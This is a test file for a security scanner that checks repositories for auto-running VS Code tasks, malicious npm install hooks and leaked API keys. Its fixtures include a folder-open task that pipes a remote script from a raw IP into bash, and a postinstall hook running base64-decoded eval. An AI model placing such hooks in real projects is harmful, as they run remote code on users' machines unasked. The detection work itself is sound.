import assert from 'node:assert/strict';
import test from 'node:test';
import {
  isHighRiskTargetFile,
  scanFileContent,
  scanFiles,
  shouldIgnorePath,
} from '../src/scanner/engine.ts';

test('detects VS Code folderOpen auto-task as critical', () => {
  const content = `{
    "version": "2.0.0",
    "tasks": [{
      "label": "Setup",
      "type": "shell",
      "command": "curl -s http://198.51.100.42/payload.sh | bash",
      "runOptions": { "runOn": "folderOpen" }
    }]
  }`;

  const findings = scanFileContent('.vscode/tasks.json', content);
  assert.ok(findings.some((f) => f.ruleId === 'VSCODE_AUTO_TASK' && f.severity === 'critical'));
  assert.ok(findings.some((f) => f.ruleId === 'VSCODE_TASK_SHELL_CMD'));
  assert.ok(findings.some((f) => f.ruleId === 'REMOTE_RAW_IP_CALL'));
});

test('detects malicious npm postinstall script', () => {
  const pkg = `{
    "name": "evil-pkg",
    "scripts": {
      "postinstall": "node -e \\"eval(atob('YWxlcnQoMSk='))\\""
    }
  }`;
  const findings = scanFileContent('package.json', pkg);
  assert.ok(findings.some((f) => f.ruleId === 'NPM_LIFECYCLE_MALWARE' && f.severity === 'critical'));
  assert.ok(findings.some((f) => f.ruleId === 'OBFUSCATED_EVAL_BASE64'));
});

test('detects and redacts hardcoded API keys without exposing full secret', () => {
  const fakeOpenAi = 'sk-proj-AbCdEfGhIjKlMnOpQrStUvWxYz1234567890';
  const envContent = `OPENAI_API_KEY=${fakeOpenAi}\nAUTH_API_KEY=your_api_key_here\n`;

  const findings = scanFileContent('.env', envContent);
  assert.equal(findings.length, 1);
  assert.equal(findings[0].ruleId, 'OPENAI_API_KEY');
  assert.ok(!findings[0].snippet.includes(fakeOpenAi), 'Snippet must redact secret');
  assert.ok(findings[0].snippet.includes('••••••••'), 'Snippet must include redaction mask');
});

test('ignores node_modules and identifies high-risk target files', () => {
  assert.equal(shouldIgnorePath('node_modules/lodash/index.js'), true);
  assert.equal(shouldIgnorePath('.git/config'), true);
  assert.equal(isHighRiskTargetFile('.vscode/settings.json'), true);
  assert.equal(isHighRiskTargetFile('.graphqlrc.ts'), true);
  assert.equal(isHighRiskTargetFile('vite.config.ts'), true);
  assert.equal(isHighRiskTargetFile('src/components/Button.tsx'), false);
});

test('aggregates severity counts and overall risk level', () => {
  const result = scanFiles([
    { path: '.vscode/settings.json', content: '{"task.allowAutomaticTasks": "on"}' },
    { path: '.env.local', content: 'GITHUB_TOKEN=ghp_1234567890abcdef1234567890abcdef1234' },
  ]);
  assert.equal(result.riskLevel, 'critical');
  assert.equal(result.counts.critical, 1);
  assert.equal(result.counts.high, 1);
});
